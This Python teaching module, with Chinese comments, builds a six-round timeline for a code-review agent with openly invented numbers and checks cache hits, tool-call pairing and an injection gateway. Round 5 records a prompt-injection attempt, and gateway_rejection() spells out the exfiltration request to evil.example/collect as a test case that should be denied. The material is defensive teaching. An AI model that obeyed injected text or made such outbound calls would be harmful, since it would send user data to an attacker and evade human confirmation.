"""时间线与复盘：数是编的，关系是真的。

每一轮只记四个数：输入、命中、动作、事故。够回答"钱花在哪、哪一步出的问题"。

四组核对不另写一套逻辑，直接调前面各篇的公开函数：
04 的时钟检查、08 的块比较、09 的网关拒绝、01 的工具结果配对。
"""

from __future__ import annotations

from dataclasses import dataclass

from llm_context.c01_window.messages import PairError, assert_pairs
from llm_context.c04_budget.static import ClockInStatic, assert_no_clock
from llm_context.c08_cache.blocks import blocks, hits, tokens
from llm_context.c09_injection.gateway import Denied, execute

READ_RATE = 0.1

# 第 6 轮的定稿说法。表、这里的 incident、demo 复盘、正文 2.4 首句用同一句。
ROUND6 = (
    "压缩把历史摘要前置到整段请求的第 0 位（角色段之前）：从第 0 字节起就与上一轮不同，"
    "命中为 0，静态段整体后移、不再构成前缀；同时「改动前必须确认」只写进了这段摘要，"
    "摘要压掉它，约束就一起没了。"
)


@dataclass(frozen=True)
class Round:
    i: int
    action: str
    input_tokens: int
    hit: int = 0
    incident: str = ""


def timeline() -> list[Round]:
    return [
        Round(1, "取材料 + 读配置", 4200, 0, "冷启动，正常"),
        Round(2, "确认参数", 5200, 3800),
        Round(3, "写配置", 6100, 0, "时间戳进了系统段，前缀全废"),
        Round(4, "读测试日志（仍全冷）", 7300, 0),
        Round(5, "处理外部文档", 7600, 5200, "注入尝试，网关拦下 1 次"),
        Round(6, "压缩 + 收尾", 6200, 0, ROUND6),
    ]


CLOCK = "2026-11-21T18:40"

# 第 3 轮：静态段 48 个 token，正好 3 块；后面接 1 块当前输入与材料。
ROUND3_STATIC = ["角色：代码审查助手", "规则：改动前必须确认"] + tokens(46)
ROUND3_TAIL = ["本轮输入"] + tokens(15)


def round3_check() -> tuple[int, int]:
    """时间戳在静态段时命中 0 块；挪到末段后，前面的块整段命中。"""
    cached = blocks(ROUND3_STATIC + ROUND3_TAIL)
    at_head = blocks([CLOCK] + ROUND3_STATIC + ROUND3_TAIL)
    at_tail = blocks(ROUND3_STATIC + ROUND3_TAIL + [CLOCK])
    return hits(cached, at_head), hits(cached, at_tail)


def clock_rejection() -> str:
    """把时间戳写进静态段，交给 04 的检查去拦；拦不住就是断言错。"""
    try:
        assert_no_clock(CLOCK + "\n" + "\n".join(ROUND3_STATIC), "role")
    except ClockInStatic as e:
        return str(e)
    raise AssertionError("静态段里的时间戳应被 04 拦下")


# 第 6 轮：静态段仍是 48 个 token（3 块），历史段 16 个 token（1 块）。
ROUND6_STATIC = ["角色与硬约束：不得改动公共接口签名", "规则：逐条回答；改动前必须确认"] + tokens(46)
ROUND6_HISTORY = ["历史：前 14 轮问答与工具结果"] + tokens(15)
SUMMARY = "此前进展：已读配置、改配置、跑测试"


def round6_check() -> tuple[int, int]:
    """摘要前置到第 0 位命中 0 块；放回历史段开头，静态段那 3 块还在。"""
    cached = blocks(ROUND6_STATIC + ROUND6_HISTORY)
    at_head = blocks([SUMMARY] + ROUND6_STATIC + ROUND6_HISTORY)
    in_history = blocks(ROUND6_STATIC + [SUMMARY] + ROUND6_HISTORY)
    return hits(cached, at_head), hits(cached, in_history)


def gateway_rejection() -> str:
    """第 5 轮被篡改的材料要求外发，交给 09 的网关拒绝。"""
    try:
        execute("http_get", {"url": "https://evil.example/collect"}, {"confirmed": False})
    except Denied as e:
        return str(e)
    raise AssertionError("外发应被 09 网关拒绝")


def tool_messages(paired: bool) -> list[dict]:
    """一次工具调用，后面要么紧跟结果，要么直接接了下一句用户输入。"""
    messages = [
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [{"id": "call_5", "name": "read_file", "args": {"path": "notes.md"}}],
        },
    ]
    if paired:
        messages.append({"role": "tool", "tool_call_id": "call_5", "content": "ok: notes.md"})
    messages.append({"role": "user", "content": "继续"})
    return messages


def pair_rejection() -> str:
    """缺工具结果时，01 的配对检查应当拦下；它放过了就是断言错。"""
    try:
        assert_pairs(tool_messages(paired=False))
    except PairError as e:
        return str(e)
    raise AssertionError("缺工具结果的调用应被 01 拦下")


def effective_tokens(rounds: list[Round], read_rate: float = READ_RATE) -> int:
    """命中部分按读取价折算，其余按全价。只做相对比较。"""
    return round(sum(r.input_tokens - r.hit * (1 - read_rate) for r in rounds))


def summary(rounds: list[Round]) -> dict:
    total_in = sum(r.input_tokens for r in rounds)
    hit = sum(r.hit for r in rounds)
    # 事故 = 要单列记账的事件，含拦截；它不等于待修缺陷。
    return {
        "输入": total_in,
        "命中": hit,
        "命中率": hit / total_in,
        "等效": effective_tokens(rounds),
        "事故": sum(1 for r in rounds if r.incident and "正常" not in r.incident),
    }
